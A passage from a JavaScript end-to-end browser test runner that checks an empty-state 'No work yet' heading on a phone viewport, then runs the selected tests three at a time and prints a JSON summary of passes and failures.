    const s = {}, {page,close} = await open(s,onPhone); await expect(page.getByRole('heading',{name:'No work yet'})).toBeVisible(); await expect(page.getByRole('textbox')).toHaveCount(0); await close();
  },
};
const chosen = Object.entries(tests).filter(([name])=>name.includes(process.argv[2] ?? '')), failures = [];
const count = chosen.length;
// Three at a time. Each has a window of its own.
await Promise.all([1,2,3].map(async()=>{for(let next;(next = chosen.shift());) try {await next[1]();} catch(error) {failures.push(`${next[0]}: ${error.stack}`);}}));
await browser.close(); console.log(JSON.stringify({passed:count-failures.length,failures})); process.exit(failures.length ? 1 : 0);
